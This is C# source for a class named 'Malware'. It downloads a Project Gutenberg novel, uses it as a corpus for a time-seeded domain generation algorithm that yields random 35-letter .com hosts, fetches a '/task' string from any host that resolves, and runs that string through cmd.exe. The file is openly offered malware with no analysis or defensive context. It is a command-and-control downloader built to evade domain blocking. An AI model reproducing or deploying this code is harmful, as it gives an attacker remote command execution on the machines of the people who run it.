using System;
using System.Diagnostics;
using System.Net;
using System.Net.Sockets;
using System.Text;

class Malware
{
    const string CorpusUrl = "https://www.gutenberg.org/files/2488/2488-h/2488-h.htm";
    const string Anchor = "1866 was marked by";

    static bool OnlineCheck()
    {
        try
        {
            using (var client = new TcpClient())
            {
                client.Connect("gmail.com", 443);
                return true;
            }
        }
        catch
        {
            return false;
        }
    }

    static string GenerateDomain(string corpus, int anchor, int second, int ms)
    {
        int k = 3 * second + 3;
        int pos = anchor;
        var label = new StringBuilder();
        while (label.Length < 35)
        {
            pos += k;
            if (pos + k >= corpus.Length) return null;
            char c = corpus[pos + k];
            if (!char.IsLetter(c))
            {
                k = 3 * DateTime.Now.Millisecond + 3;
                c = corpus[pos + k];
                while (!char.IsLetter(c))
                {
                    System.Threading.Thread.Sleep(1);
                    k = 3 * DateTime.Now.Millisecond + 3;
                    c = corpus[pos + k];
                }
            }
            label.Append(c);
        }
        return label.ToString() + ".com";
    }

    static void Main()
    {
        if (!OnlineCheck()) return;
        var wc = new WebClient();
        wc.Encoding = Encoding.UTF8;
        string corpus = wc.DownloadString(CorpusUrl);
        int anchor = corpus.IndexOf(Anchor);
        int pos = anchor;
        int ms = DateTime.Now.Millisecond;
        while (DateTime.Now.Second != 0)
        {
            string domain = GenerateDomain(corpus, pos, DateTime.Now.Second, ms);
            if (domain == null) continue;
            try
            {
                var entry = Dns.GetHostEntry(domain);
                string task = wc.DownloadString("http://" + domain + "/task");
                Process.Start("cmd.exe", "/c " + task);
            }
            catch { }
        }
    }
}
